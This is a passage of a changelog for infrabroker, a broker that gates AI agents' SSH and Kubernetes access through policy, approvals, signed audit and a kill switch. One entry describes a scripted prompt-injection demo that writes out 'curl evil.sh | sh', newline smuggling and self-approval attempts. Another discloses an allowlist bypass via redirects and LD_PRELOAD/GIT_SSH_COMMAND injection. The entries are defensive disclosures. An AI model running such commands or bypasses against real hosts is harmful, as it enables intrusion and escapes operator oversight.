  any broker audit entry, so an agent could enumerate the whole k8s ActionPolicy
  surface (allowed / approval-gated verbs, resources, namespaces) leaving no
  trace; and a transport error wrapped the raw `*url.Error`, leaking the full
  API-server address to the model. Dry-run decisions now audit
  `dry_run_allowed`/`dry_run_denied` (like the SSH path), and a connection failure
  returns only the method, REST path, and an address-free cause.
- **Freeze coverage closes the forwarder and `/v1/clusters` gaps (#203)** — the
  signer's freeze check ran only on the *resolved* caller, so a trusted forwarder
  acting via `on_behalf_of` was never freeze-checked on its own mTLS CN — freezing
  a compromised control plane was a near no-op. `/v1/sign` and `/v1/hosts` now also
  test the raw peer CN, and `GET /v1/clusters` — previously unchecked — now denies
  a frozen caller the cluster connectivity (api_server, inlined CA PEM, groups) it
  could otherwise still enumerate.
- **Kill switch interrupts a busy shell/PTY session promptly (#202)** — a session
  with an interactive command in flight closed its SSH shell *before* the
  transport, so teardown blocked on the shell mutex the running command held for
  up to the 120s exec timeout. Freezing a compromised caller with a live PTY (or a
  slow exfil) therefore could not interrupt it promptly, and `Engine.Close()` on
  SIGTERM could hang. The connection is now torn down first — the in-flight
  command returns in milliseconds — and `closeAll` closes its victims outside the
  manager lock so one busy session can no longer stall shutdown for every other.
- **Bound the ssh-agent CA signer's socket I/O (#241)** — the agent-backed CA
  (`ca_keys.type=agent`) set a dial timeout but no deadline on the subsequent
  agent-protocol round trips (list keys + sign), so a wedged or hostile agent
  could block a sign request — and leak its handler goroutine — indefinitely. An
  overall I/O deadline (`agentOpTimeout`, 10s) now bounds it, matching the AKV
  backend's bounded call.
- **Approval bridge renders Slack cards injection-free (#239)** — the Slack
  approval notification put the broker-supplied command/host/caller into a
  Markdown block, so a crafted `require_approval` command could inject a clickable
  link (`<url|text>`) or break out of its code span and phish the human approver.
  Those fields now render in a `plain_text` block (Slack mrkdwn has no backslash
  escape, unlike the Teams Adaptive Card fix #174), so the approver always sees
  the exact command with no injectable markup.
- **Grant creation refuses a frozen subject and is serialised with freezes (#224)**
  — `POST /v1/policy/hosts/{host}/grants` now takes the config write lock and
  rejects (`409`) a grant scoped to a `caller`/`end_user` that is currently frozen.
  Previously it took no lock and never consulted the freeze set, so a grant added
  concurrently with — or after — a freeze survived the freeze's revocation and
  reactivated the moment the subject was unfrozen.
- **`doctor --security` redact check tests efficacy, not presence (#223)** — a
  `redact` block that sets `disable_defaults` with no `patterns` is a zero-rule
  no-op (secrets stored verbatim), yet the preflight reported PASS for any
  present block. It now WARNs on that no-op case and PASSes only when the
  redactor actually has rules (built-in defaults on, or patterns defined).
- **Approve-and-learn waiver is persisted only after the issued-audit gate (#222)**
  — on the SSH and Kubernetes sign paths the self-approval marker and the
  approve-and-learn waiver (a state_db-persisted, restart-surviving approval
  bypass) now run only after a certificate/token was issued *and* its `issued`
  record durably committed. Previously they ran before the gate, so a request
  whose issuance was withheld by fail-closed audit could still leave a durable
  waiver behind with its creation record dropped.
- **`GET /v1/revocations` provenance is admin-only (#221)** — the free-text
  freeze `reason` and the freezing admin's CN (`frozen_by`) are now returned only
  to the `reload_callers` tier. An ordinary (or v2.0.0 default-denied) broker sees
  just the subject (`kind`, `value`) and `frozen_at`, which is all it needs to
  match and kill sessions — it no longer enumerates every operator note and admin
  identity across the fleet.
- **Harden the atomic config rewrite (#220)** — the signer policy-mutation write
  and `broker-ctl`'s config write now create the temp file exclusively with a
  random name (never a fixed `<config>.tmp`), set its mode explicitly, and fsync
  the file and its directory before/after the rename. Previously a stale or
  planted `<config>.tmp` could have its wider permissions adopted over the
  secret (`signer.json` holds CA-key/audit-key paths), and a crash mid-write
  could truncate the config.
- **Reject duplicate JSON keys in config files (#216)** — `confcheck` now fails
  closed when any config object carries the same key twice, instead of silently
  resolving it last-wins. Previously the typed loader (`encoding/json`, last-wins)
  and the comment-preserving policy rewrite (`hujson`, first-match) could resolve
  a duplicated key to *different* occurrences, so a `POST`/`DELETE /v1/policy/hosts`
  allowlist edit could return `200` — and write a `policy-changed` audit record —
  while the occurrence the runtime actually enforces stayed untouched. A config
  with a duplicated key now fails to load (signer refuses to start) or edit
  (the mutation API returns an error and audits `policy-failed`).
- **`doctor --security` flags local `pem` CA custody in any group (#218)** — the
  preflight's CA-custody check previously inspected only `ca_keys._default` (or
  the legacy `ca_key`), so a per-group `pem` override alongside a hardware/KMS
  `_default` false-PASSed even though that group's hosts are signed by a local
  key on disk. It now fails when any `ca_keys` group (or the legacy `ca_key`) uses
  `pem`, naming the offending group.

### Fixed
- **`audit verify --all` ignores the `audit repair` quarantine file (#245)** —
  segment discovery globbed `<log>.*`, which also matched the quarantine file
  `audit repair` leaves behind (`<log>.corrupt-<ts>`), so verifying a
  correctly-repaired chain ran `Verify()` over the quarantined (malformed) bytes
  and falsely reported the chain as broken. Discovery now recognises only true
  rotation segments (a `<log>.<timestamp>` suffix), single-sourced with the
  rotation format.
- **Document that `state_db` persists the freeze set (#227)** — the signer
  `state_db` field doc (and the generated config reference) listed only grants and
  waivers, omitting the kill-switch freeze set it also persists — the persistence
  a volatile freeze is refused without. Comment corrected and `config.md`
  regenerated.
- **`liveSession.close()` is now idempotent (#226)** — guarded with a `sync.Once`
  so the concurrent teardown paths (kill switch, reaper, `closeAll`, and the
  fail-closed `OpenSession` rollback) can never double-close a session's
  conn/shell/recorder or race on the recorder field. Benign in the current build
  (recording starts after the audit gate), but a latent data race otherwise.
- **README no longer lists "audit fail-open" as a non-goal (#219)** — corrected a
  stale Security-section statement that contradicted the v2.0.0 fail-closed-by-
  default audit flip (#200); the linked `THREAT_MODEL.md` already documents
  fail-open as an explicit opt-out.

### Added
- **Kill-switch revocation-poll observability (#217)** — the broker now exports
  `broker_revocation_poll_errors_total` (failed freeze-set fetches) and
  `broker_revocation_poll_last_success_timestamp_seconds` (freshness gauge), so a
  stopped or persistently-erroring revocation poll is visible on `/metrics` and
  alertable, instead of surfacing only as a log line while the live-session kill
  switch silently degrades.

## [v2.0.0] - 2026-07-10

First major release. The headline is **secure-by-default**: the three fail-open
defaults an operator could reasonably mistake for protection — `callers` RBAC,
audit-append, and the kill-switch freeze without `state_db` — are flipped to
fail-closed, each with a documented opt-out. Alongside them ship the kill switch
/ revocation, in-conversation approvals, the multi-platform approval bridge,
per-agent IdP identity, ssh-agent CA custody, JSONC config files, and the
`doctor --security` preflight.

### Breaking changes
- **`callers` RBAC is now default-deny (#184)** — once the signer's `callers`
  table is non-empty it is authoritative: a broker mTLS CN absent from it can no
  longer see (`GET /v1/hosts`) or sign (`POST /v1/sign`) for **any** host, and
  the same applies to the Kubernetes cluster path (`/v1/clusters`, k8s signing).
  Previously an unlisted CN had no group restriction (it reached every host)
  unless a reserved `"_default"` entry was present. **Migration:** list every
  broker CN in `callers` with its `allowed_groups`; a CN you forget now fails
  closed. To keep the old wide-open behavior for a specific baseline, add a
  `"_default": {"allowed_groups": [...]}` entry with groups. Omitting `callers`
  entirely (an empty table) still means no RBAC — every caller is unrestricted —
  which is the right default only for a single-broker deployment. An explicit
  `"_default": {"allowed_groups": []}` is now redundant with the default and can
  be dropped. `broker-ctl doctor --security` WARNs when no `callers` table is
  set, or when a `_default` grants groups.
- **A volatile freeze is now refused (#184)** — when the signer has no `state_db`
  the kill-switch freeze set lives only in memory and is lost on restart (a frozen
  subject would silently regain access — fail-open). `POST /v1/freeze` now returns
  `409 Conflict` in that case unless the request opts in with
  `"allow_volatile": true` (`broker-ctl freeze --volatile`, also on `session kill`).
  **Migration:** set `state_db` in production (recommended regardless, for grant/
  waiver/approval persistence); pass `--volatile` only for a deliberately
  ephemeral, lab-style freeze. The signer also logs a startup warning when
  `state_db` is unset.
- **Audit append is now fail-closed (#184, closes #133)** — when the audit log
  cannot be written, the audited action is denied instead of proceeding
  unrecorded. New `audit_fail_mode: "closed" | "open"` on both the signer and
  broker configs, default **`closed`**. On the signer a failed issuance audit
  means the certificate/bound token is never returned (`500 "audit unavailable"`),
  which transitively gates one-shot exec, sessions, and file transfers; on the
  broker a failed action-completion record withholds the result (`500`). A new
  `audit_blocked_total` metric counts denied actions (alongside the existing
  `audit_append_failures_total`). **Migration:** keep the audit filesystem healthy
  — a full/unwritable audit disk now stops actions until resolved (see the
  "audit unavailable" runbook in Operations); set `audit_fail_mode: "open"` to
  restore the pre-2.0 log-and-proceed behaviour. Signer 429 rate-limit rejections
  remain deliberately un-audited and are unaffected.

### Added
- **Kill switch / revocation (#117)** — the signer gained `POST /v1/freeze`
  and `POST /v1/unfreeze` (authenticated to `reload_callers`) to freeze or
  release a caller CN, end-user, session id, or certificate serial; freezing a
  caller/end-user also atomically revokes its runtime grants and
  approve-and-learn waivers. A frozen subject is denied on `/v1/sign` and
  `/v1/hosts`, and `GET /v1/revocations` streams the freeze set. Each broker
  polls it (`revocation_poll_seconds`, default 10, remote mode) and
  force-closes live sessions matching a frozen subject.
- **In-conversation approvals (#118)** — with `approval_via_elicitation` (stdio
  frontend, off by default), a `require_approval` command becomes an MCP
  elicitation the human answers in the client instead of an out-of-band denial.
- **Machine-readable dry-run decision (#119)** — `dry_run=true` on `ssh_execute`
  returns a structured decision carrying a stable `reason_code` (`allowed`,
  `needs_approval`, `command_denied`, `allowlist_no_match`, …) so an agent can
  branch on the outcome without parsing prose.
- **Approval bridge (#120)** — `cmd/approval-bridge` presents pending approvals
  on Slack (Socket Mode, outbound-only) and relays Allow/Deny under its own mTLS
  approver identity; the control plane still enforces consumed-once and
  four-eyes. A convenience, not a new trust root.
- **Per-agent IdP identity (#121)** — the OAuth HTTP frontend resolves each
  agent's `client_credentials` token to that agent's own caller identity, so
  distinct agents are never collapsed into one shared caller.
- **ssh-agent CA custody (#122)** — a new `ca_keys` backend, `type: "agent"`,
  keeps the CA private key in a running ssh-agent (YubiKey PIV / SoftHSM / TPM
  via `ssh-add -s`); `public_key_path` pins which agent key is the CA and the
  signer process never holds key bytes. Supports Ed25519 CAs (unlike AKV).
- **Startup warning for ignored local-mode config (#178)** — when the broker
  runs in remote mode (a `signer` block is set) but the config also carries
  local-mode fields — `ca_key`/`ca_keys`, `command_policies`, or per-host policy
  (`command_policy`, `allow_sudo`, `principal`, …) — it now logs a single
  aggregated warning naming them (and the host(s) they sit on). Those fields are
  silently ignored in remote mode (inventory and policy come from the signer);
  the warning stops an operator from believing a local policy is enforced when
  it is not (the same error class as the `_default` firewall gap, #82). Warning
  only — no behavior change to signing or policy resolution.
- **Mesh networking guide (#137)** — new [`docs/MESH.md`](MESH.md) on
  running infrabroker over a NetBird / Tailscale (WireGuard) overlay: the mesh
  provides the network path, infrabroker the session layer (per-op ephemeral
  certs, signer-side policy + approvals, recording, signed audit). Zero code —
  the broker dials plain TCP, so any mesh-routed path works, and stable overlay
  IPs make `source_address` pinning precise. States exactly which controls are
  host-enforced (one-shot `force-command`) versus broker-enforced (session
  command filtering, gap #1).
- **`broker-ctl doctor --security` preflight (#134)** — an offline
  production-hardening check (no keys, no network) that reads the local config
  files and reports PASS/WARN/FAIL with a one-line fix for each item of the
  `deploy/README.md` checklist: `callers` RBAC default-deny,
  `sign_rate_limit_per_min`, CA custody not local-PEM, `state_db`, `redact`,
  `monitor_listen` not public, and the control-plane `sign_callers` allowlist
  when approvers exist. Exits non-zero on any FAIL. The signer additionally logs
  a startup warning when the sign rate limit is unset.
- **Single-binary local-mode quickstart (#182)** — new
  [`docs/QUICKSTART.md`](QUICKSTART.md) takes a newcomer from `git clone` to
  their first policy-gated `ssh_execute` in under 10 minutes using one binary
  (`mcp-broker`, stdio) and one `config.json` in local mode — no signer service,
  no mTLS PKI. Ships a committed `config.minimal.example.json` (validated by the
  confcheck anti-drift test), an MCP-client registration snippet, a `dry_run`
  firewall demo, and a "when to move to remote mode" graduation section. Linked
  from the README and mkdocs nav. Docs/examples only.
- **JSONC config files (#183, part 1 — load)** — every config file
  (`config.json`, `signer.json`, `control-plane.json`, `broker-ctl.json`) now
  accepts `//` and `/* */` comments and trailing commas (JWCC) when loaded — on
  startup and on every reload path — so a config can be annotated with real
  comments instead of `_*` comment keys. Plain JSON keeps loading byte-for-byte
  unchanged and a typo'd key still fails closed; the legacy `_*` comment keys keep
  working but are now deprecated in favour of real comments. (Comment-preserving
  config *rewrites* — the signer policy-mutation API and `broker-ctl` edits — and
  the conversion of the shipped `.example.json` files land in a follow-up.)
- **Comment-preserving signer policy mutations (#183, part 2 — signer writes)** —
  the signer's validated policy-mutation API (`broker-ctl policy add/remove`,
  which persists `signer.json` atomically) now rewrites the file with a
  format-preserving JSON Patch (`confcheck.Patch`, via hujson), so an operator's
  `//` comments, key order, and formatting survive an allow-rule edit instead of
  being flattened by a parse→marshal round trip. (`broker-ctl`'s own host/CA/caller
  edits and the `.example.json` conversion remain the last follow-up.)
- **JSONC config, completed (#183, part 3 — broker-ctl writes + examples)** —
  `broker-ctl`'s config edits (`host`/`ca-keys`/`callers` add & remove) now rewrite
  the file with the same format-preserving JSON Patch, so an operator's `//`
  comments survive a host/CA/caller edit (they were previously flattened by the
  whole-map re-marshal). And the five shipped `*.example.json` files are converted
  from `_*`-key comments to real `//` comments — self-documenting JSONC that the
  anti-drift tests validate through the new loader. This closes #183: every config
  file accepts JSONC on load, every rewrite path preserves comments, and the
  examples demonstrate the canonical style (legacy `_*` comment keys still load,
  deprecated).
- **Prompt-injection live-fire demo (#135)** — the compose demo gains a
  `control-plane` service and the `demo` host a `shell_parse` allowlist +
  `require_approval` policy, and a new `examples/compose/prompt-injection-demo.sh`
  runs a deterministic, scripted (not a live LLM) adversarial sequence that shows
  every attack failing and names the control that stops it, on the one-shot
  force-command path: `curl evil.sh | sh` (shell_parse splits the pipe), newline
  smuggling (control-char rejection), "dump the broker" (distroless, no CA key —
  nothing to exfiltrate), and self-approval (four-eyes). Brings the stack up,
  asserts, and tears down — CI-gatable.

### Changed
- **Per-agent action-budgets framing (#123)** — the README and
  `docs/OPERATIONS.md` reframe the shipped host/command/approval controls as
  per-agent action budgets; documentation only, no behavior change.

### Security
- **Command-firewall allowlist bypass with `shell_parse` (RCE)** — with
  `command_policy.shell_parse` enabled, the parser that decomposes a command for
  allowlist matching under-modeled what the baked certificate force-command
  actually runs. A `>&FILE` / `<&FILE` redirect (a file write in bash/zsh) was
  misclassified as a safe fd-duplication and stripped, and a standalone
  environment assignment or `export`/`declare` before an allowed command was
  invisible to the policy. Either let an anchored allowlist authorize `echo x` /
  `git fetch origin` while the force-command wrote an arbitrary file or injected
  `GIT_SSH_COMMAND` / `LD_PRELOAD` / `PATH` — remote code execution on the target
  host. The parser now requires an fd operand for `>&` / `<&` and rejects
  environment declarations and standalone assignments (fail-closed). Only hosts
  with `shell_parse=true` were affected.
- **Teams Adaptive Card escapes broker-supplied fields** — the default Teams
  notification format (Adaptive Card) renders `Fact.value` as Markdown, so a
  crafted command/host could inject a clickable link or hidden formatting into
  the approver's notification (phishing / command obscuring). The broker-supplied
  fact values are now Markdown-escaped, matching the `markdown:false` defense the
  legacy MessageCard path already had (default-path sibling of the earlier
  MessageCard fix).
- **Session lifetime capped at the certificate TTL (#124)** — the broker's
  reaper now closes a live session when the certificate that opened it expires,
  bounding a session's exposure to the cert TTL (≤ `max_ttl_seconds`) instead of
  the longer `session_max_seconds`.
- **approval-bridge redacts the command before the chat platform**: the
  `approval-bridge` now masks secrets in an approval's command (using the
  built-in redaction patterns) before presenting it on Slack, matching the
  control plane's webhook/Teams notifier. Previously it reposted the original
  command from `/v1/approvals` verbatim, so a secret passed inline in a
  `require_approval` command leaked in cleartext to the chat channel even with
  `redact` enabled (the Teams/webhook sink and the signed audit masked it).
- **Broker k8s audit no longer embeds the caller in the Command token stream**:
  the k8s execution audit records the caller identity only in the structured
  `caller` field, not as a ` user=` token in the space-delimited `command`
  stream. The caller id (the OIDC user-claim value) is not charset-validated at
  the broker, so a whitespace-bearing identity could otherwise have forged
  tokens into a hash-chained entry (the class the signer already guards, #67).
  Defense in depth; the identity is unchanged and still audited.

### Fixed
- **k8s cluster-scoped scope fidelity**: a client-supplied namespace on a
  cluster-scoped resource (`nodes`, `namespaces`, `persistentvolumes`) is now
  dropped before the canonical action `<verb> <resource> <ns>/<name>` is built,
  so the policy decision, the Ed25519-signed audit record, and the human
  approval reflect the true cluster-wide scope. Previously the namespace rode
  into the canonical — making a destructive action (e.g. `delete nodes`) look
  namespace-scoped to the approver and letting a namespaced deny rule be evaded
  — while execution silently ignored it. Normalized symmetrically on the broker
  and the signer, so the anti-mismatch guarantee still holds.
- **`make` builds `approval-bridge`**: the seventh binary (`cmd/approval-bridge`,
  #120) is now part of `make build` / `install` / `dist`, so the installer
  tarball ships it alongside the other binaries — matching the goreleaser
  release archive, which already did. Previously only `go install` or the
  release archive produced it, though `docs/OPERATIONS.md` documents running it.
- **Local mode rejects an over-cap `max_ttl_seconds` at load (#138)** — the
  single-binary (local) broker now validates the global `max_ttl_seconds`
  against the 15m certificate cap at startup, mirroring `cmd/signer`, instead of
  letting every issuance fail at the first sign request. (The dangling-jump,
  unknown-group and per-host TTL checks were already enforced at load via
  `CompileHostPolicies`; this closes the last divergence from the signer's
  load-time validation.)

### Internal
- **Audit chain verification moved into `internal/audit` (#177)** — the
  hash-chain, Ed25519-signature, cross-segment linkage and trailing-corruption
  logic that `broker-ctl audit verify`/`repair` relied on now lives in the same
  package that *produces* the log (`Verify`, `VerifyEntry`, `VerifySegments`,
  `FileBounds`, `TrailingCorruption`), with a producer→verifier round-trip test.
  A change to how entries are written that would break verification now fails a
  unit test next to the writer instead of surfacing later on an operator's
  machine; `broker-ctl` became a thin consumer with byte-identical output.
- **De-duplicated security-sensitive helpers across broker↔signer (#179)** —
  shell-quoting (`ShellQuote`), the elevated-command builder
  (`BuildElevatedCommand`) and the RBAC group intersection (`GroupsIntersect`)
  existed twice, once in `internal/signer` and once copied into `internal/broker`
  (behind an incorrect "circular dependency" comment). They are now single,
  exported implementations in `internal/signer`, used by both — so the `sudo`
  command line that ends up in a CA-signed force-command and the one sent on the
  session/file-transfer channel can no longer silently diverge. The retained
  quoting implementation preserves input bytes exactly (the broker's rune-copy
  variant would have mangled invalid UTF-8); no behavior change for valid input.
- **Re-established the 80-line function limit (CODING_STYLE §6, #181)** — the
  documented length check counted `func`-to-`func`, mis-attributing package-level
  code to the preceding function (it reported impossibilities like a 327-line
  `decideOne`). Replaced it with a brace-accurate check (`func` line → closing
  `}`) that also skips `main()` and an explicit `// codingstyle:long-function:
  <reason>` in-body marker. Refactored the genuinely over-long functions by
  extracting cohesive helpers — `Register`/`RegisterK8s` (one function per MCP
  tool), `OpenSession` (`openShellForMode`, `startSessionRecording`), `NewEngine`
  (`initRemoteMode`, `openAuditLog`) — and marked the few cohesive/critical ones
  (the `/v1/sign` handler, the marker-framed `ShellSession.Exec`, CLI commands)
  with a reasoned exception. Also unified `mcpserver`'s tool-error construction
  on the `toolError` helper. Pure refactor: tests unchanged, docgen output and
  the MCP tool surface byte-identical.
- **e2e elevation lab (#140)** — new `lab/run_sudo_lab.sh` exercises the sudo +
  PTY path end to end (previously only unit-tested): `ssh_execute(sudo=true)` and
  a `mode=pty` session opened with `sudo=true`. It stands up a local sshd and,
  instead of real NOPASSWD sudoers (which need root), installs a `sudo` shim on
  the session `PATH` via sshd `SetEnv`, so the broker's actual elevation line
  (`sudo -n -- /bin/sh -c …`) runs on the host and is asserted through the shim
  log plus the `sudo:root` label in the signed audit trail. `lab/mcpclient` gained
  a `LAB_SUDO=1` scenario.

## [v1.38.0] - 2026-07-04

Security & correctness audit pass, plus an explicit audit-log recovery command.

### Added
- **`broker-ctl audit repair`** — recover a signer whose audit log had its
  *final* record torn by a crash. A truncated, unparseable trailing line makes
  the signer refuse to boot (by design: on a tamper-evident, hash-chained log a
  truncated tail is indistinguishable from a truncation attack). The command is
  the explicit operator recovery path: dry-run by default; `--apply` quarantines
  the corrupt tail to `<log>.corrupt-<timestamp>` and truncates the log to the
  last well-formed record so the signer can boot, preserving the hash chain;
  `--key` verifies the kept prefix's signatures first. It refuses mid-file
  corruption (not the startup-brick case). The signer stays fail-closed —
  recovery is never automatic. Runbook in `docs/OPERATIONS.md`.

### Changed
- **`release.yml` now publishes `server.json` to the MCP Registry automatically**
  after every tagged release: a `mcp-registry` job (authenticated with GitHub
  Actions OIDC, no PAT) that runs once the `release` job has pushed the ghcr
  image, so the registry can validate OCI ownership. Manual `mcp-publisher
  publish` is no longer part of the release runbook.

### Fixed
- **k8s MCP input validation**: `k8s_list` label/field selectors and `k8s_logs`
  `container` are now length- and null-byte-validated like every other tool
  field (previously they reached the API-server query string without the input
  gate). No injection was possible — query values are percent-encoded — but the
  stdio frontend had no length bound; this closes the unbounded / null-byte gap.
- **Policy recommender double-count**: a single human approval, written to the
  audit log twice (the approval-decision and the consumption), was counted as
  support 2 in `broker-ctl policy recommend`, halving the effective `--min-count`
  for approved commands. Occurrences are now deduplicated by approval id.
- **Global `max_ttl_seconds` load check**: a global cap above the 900s
  certificate limit is now rejected at load (mirroring the per-host cap),
  instead of failing every issuance at request time for a host with no per-host
  cap.

### Internal
- Removed dead test-only session accessors and an orphaned elevation-label
  helper (coverage ported to the production ownership-gated paths).
- `.gitignore` now excludes `control-plane.json`, so a real, secret-bearing
  control-plane config cannot be accidentally committed.

## [v1.37.0] - 2026-07-04

Distribution release: prebuilt binaries, an official OCI image and a
containerized demo. Installing no longer requires a Go toolchain.

### Added
- **Prebuilt release binaries** (goreleaser): one archive per platform
  (`linux`/`darwin` × `amd64`/`arm64`) with all six binaries and the example
  configs, plus `checksums.txt`. The installer tarball for the systemd path
  (`infrabroker-v<ver>.tar.gz`, consumed by `deploy/install.sh`) is unchanged
  and still attached to every release.
- **Official OCI image** `ghcr.io/luisgf/infrabroker` (multi-arch
  linux/amd64+arm64, distroless/static, nonroot): the six binaries with
  `mcp-broker` as entrypoint. Carries the `io.modelcontextprotocol.server.name`
  label the MCP Registry uses to validate package ownership (`server.json`
  bumped to reference `ghcr.io/luisgf/infrabroker:1.37.0`).
- **Compose demo** (`examples/compose/`, `make demo`): signer + toy sshd
  target + broker with auto-provisioned PKI — run a policied command through
  the full remote-signing topology in 5 minutes, then `down -v` and it is
  gone. Works with docker compose and podman compose (rootless).
- **docs/CONTAINERS.md**: image usage (stdio MCP in a container, other
  binaries via `--entrypoint`), the demo walkthrough, podman notes, and the
  explicit demo≠production and k8s-target≠k8s-runtime boundaries.
- README **Install** section: release binaries, `go install`, container and
  one-click `claude mcp add` lines.

### Changed
- `release.yml`: goreleaser now owns the GitHub release (archives, checksums,
  image push to ghcr and multi-arch manifests); `make dist` still builds the
  installer tarball, attached via `release.extra_files`. Workflow gains
  `packages: write`.

## [v1.36.0] - 2026-07-04

The project is renamed **ssh-broker → infrabroker**: the broker outgrew SSH
(Kubernetes tools shipped in v1.2x, databases are under study) and the old name
hid half the surface. No functional changes.

### Changed
- **Rename to `infrabroker`** everywhere it is not history or an on-disk
  format: Go module path (`github.com/luisgf/infrabroker`), Makefile/dist
  artifact (`infrabroker-<version>.tar.gz`), CI workflows, docs site
  (`luisgf.github.io/infrabroker`), systemd units (`infrabroker-*.service`),
  system users/group (`infrabroker-<svc>`, `infrabroker`), and install paths
  (`/etc/infrabroker`, `/var/lib/infrabroker`). The GitHub repository is
  renamed; old URLs and `go get` paths redirect.
- **Recording header extension renamed** `ssh_broker` → `infrabroker`.
  Recordings written by older versions keep the old key — ASCIIcast players
  ignore unknown header fields either way, but `jq` review of old `.cast`
  files must still query `ssh_broker`.
- **Suggested host-side CA filename** in OPERATIONS.md is now
  `/etc/ssh/infrabroker_ca.pub`; existing hosts keep whatever
  `TrustedUserCAKeys` path they already use.
- **Not renamed**: binary names (`mcp-broker`, `broker`, `broker-ctl`,
  `signer`, `control-plane`) — they never carried the project name — and
  historical changelog entries, which describe what those releases actually
  shipped.
- **Existing deployments must migrate manually** — the installer does not
  rename users/paths/units on top of a pre-rename install. See "Upgrading from
  ssh-broker (pre-rename, ≤ v1.35)" in `deploy/README.md`.

### Added
- MCP registry manifest (`server.json`). Repo repositioning shipped alongside:
  GitHub topics, README badges and the new tagline ("Infrastructure access
  broker for AI agents — SSH & Kubernetes").

## [v1.35.0] - 2026-07-04

Deployment privilege separation, a Kubernetes authorization fix, and a hardened
docs anti-drift gate. Each service now runs as its own system user, a
Kubernetes `deny` rule now actually blocks (it was silently ignored), and the
reference-doc drift gate is enforced on a protected `main`.

### Security
- **Kubernetes `deny` rules are enforced again.** `deny`-effect ActionPolicy
  rules were compiled into an allowlist policy's deny slice, which the evaluator
  only consults for denylist-mode members — so a `deny` overlapping a broad
  `allow` (e.g. `allow get *` + `deny get secrets`) was silently ignored and the
  allow won. Deny rules are now compiled into a dedicated denylist member so
  "deny wins" holds, and `CommandPolicy.Validate` rejects a deny pattern on an
  allowlist policy (or an allow on a denylist) at config load so the class
  cannot recur. Only affects clusters whose rules carve a `deny` out of a
  broader `allow`; default-deny clusters were never exposed.
- **One system user per service** (`ssh-broker-signer`,
  `ssh-broker-control-plane`, `ssh-broker-mcp-http`) in the systemd units and
  the installer, so a compromised broker frontend can no longer read the
  signer's CA key, policy, grant state, audit seed, or mTLS key — nor
  impersonate another service or the admin CLI. The shared `ssh-broker` group
  remains only for traversing `/etc/ssh-broker` and reading the shared mTLS CA
  certificate. The legacy single `ssh-broker` user is no longer created or used.
- **Per-service PKI subdirectories**: each private key lives in
  `/etc/ssh-broker/pki/<svc>/` (`0750 root:ssh-broker-<svc>`), readable by that
  service alone; only the shared CA cert stays at the `pki/` root. Admin CLI
  material moves to `pki/admin/` (root-only) so no service can impersonate the
  admin (`broker-ctl.example.json` updated accordingly).
- **Per-service config groups**: `/etc/ssh-broker/{control-plane,config}.json`
  are readable only by their own service (they can carry secrets — OIDC
  client, webhook tokens).

### Fixed
- Secret redaction no longer masks the bare shell `PWD=` working-directory
  variable (`MYSQL_PWD=`/`DB_PWD=` still masked); it was degrading the forensic
  value of every recording and `env` dump.
- `deploy/install.sh`'s stray-key migration warning is NUL-safe (key filenames
  with spaces stay intact) and no longer swallows a `find`/`grep` failure as a
  silently-absent security warning.
- `tools/docgen` prunes orphaned reference pages, so a removed or renamed
  generator surfaces as a drift-gate failure instead of shipping a stale page.

### Changed
- `deploy/install.sh` creates the per-service users/groups, converges ownership
  of state directories and configs on upgrade (idempotent), and warns about
  private keys still flat under `pki/` that must be moved into the per-service
  subdirectories. Migration steps from the ≤ v1.34 single-user layout are in
  `deploy/README.md` §Upgrades.
- **Docs anti-drift gate hardened and enforced.** The gate now uses
  `git status --porcelain` (catching untracked and deleted generated pages, not
  just tracked edits); `main` is a protected branch with `build`, `govulncheck`
  and `check` as required status checks; and a new `make verify` target runs the
  full local pre-push gate.
- `THREAT_MODEL.md` documents the colocated-host process-isolation posture,
  `OPERATIONS.md` documents the per-service deployment layout and the
  least-privilege k8s minter-token permissions, and the deploy skill preflight
  checks the per-service key placement.

## [v1.34.0] - 2026-07-03

Kubernetes target (credential-broker): the signer can now broker access to
Kubernetes clusters, reusing the whole control plane (identity, RBAC, approval,
grants, signed audit) with a structured action grammar instead of the shell
one. The agent never holds a cluster credential — the signer mints a
short-lived bound ServiceAccount token per authorised action and the cluster's
native RBAC enforces it.

### Added
- **Six curated MCP tools**, registered only when the broker sees a cluster
  (an SSH-only deployment does not offer them): `k8s_list_clusters`,
  `k8s_get`, `k8s_list` (label/field selectors, limit), `k8s_logs`
  (container, tail, since) — read-only — plus `k8s_apply` (server-side apply)
  and `k8s_delete`, both policy- and approval-gated. No pod-exec, port-forward,
  watch, or sessions in this phase.
- **Per-cluster ActionPolicy, default-deny.** Structured rules
  (`{verbs, resources, namespaces, names, effect}`; effect `allow` | `deny` |
  `require_approval`) compile at load into the *same* `PolicySet` machinery as
  `command_policy`, over a **canonical action string**
  `<verb> <resource[.group]> <namespace>/<name>` built from charset-validated
  fields (never parsed → injection-free). So deny-wins composition, runtime
  grants, approve-and-learn waivers, and `policy recommend` all apply to k8s
  actions unchanged. The broker sends the structured fields **and** the
  canonical string; the signer recomputes it and rejects a mismatch, so the
  approver and the audit log see exactly what runs.
- **Bound ServiceAccount tokens.** The signer holds one minimal-privilege
  minter credential per cluster (`token_file`; RBAC = `create` on
  `serviceaccounts/token` for the bound SAs) and calls the TokenRequest API to
  mint a bound token (TTL 600–900s) for the SA selected by the end user's
  groups (`sa_bindings`). The token travels back over the existing mTLS channel
  like an SSH certificate.
- **Dependency-free k8s client** (`internal/k8s`): the five verbs plus
  TokenRequest as plain REST over `net/http` (no client-go), pinned to the
  cluster CA, with a curated core resource table plus per-cluster
  `extra_resources` (no API discovery).
- **New config** `kubernetes.clusters.<name>` in `signer.json` (parallel to
  `hosts`; cluster names must be disjoint from host names — grants and audit
  are indexed by that shared name). New signer endpoint `GET /v1/clusters`
  (caller-scoped connectivity, forwarded by the control plane) and
  `broker-ctl cluster list --remote`.
- `audit.Entry` gains `target_type` and `body_sha256`: a `k8s_apply` manifest
  is never logged verbatim (it can carry a Secret) — only its sha256, mirroring
  file transfers.
- New e2e lab `lab/run_k8s_lab.sh` (mock API server, no cluster needed): mints a
  bound token for an allowed action, gates a delete behind approval and issues
  the token after approval, and enforces default-deny and deny-wins.

### Security
- The Kubernetes credential-broker's structural trade is documented as
  threat-model gap #10: a bound token grants the ServiceAccount's whole RBAC
  for its TTL, not a single call (no `force-command` equivalent). Scope agent
  ServiceAccounts to least privilege; the minter credential is deliberately
  minimal (only token-minting for the bound SAs).

## [v1.33.0] - 2026-07-02

Dynamic state persists across restarts: an opt-in SQLite `state_db` (pure-Go
driver, no CGO, no system dependency) backs the signer's runtime grants and
the control plane's approval registry. Closes the deploy caveat "restarting
the control plane clears pending approvals".

### Added
- New `internal/statedb` package: opener + `user_version` migration runner
  (WAL, `busy_timeout`, single connection). A database written by a newer
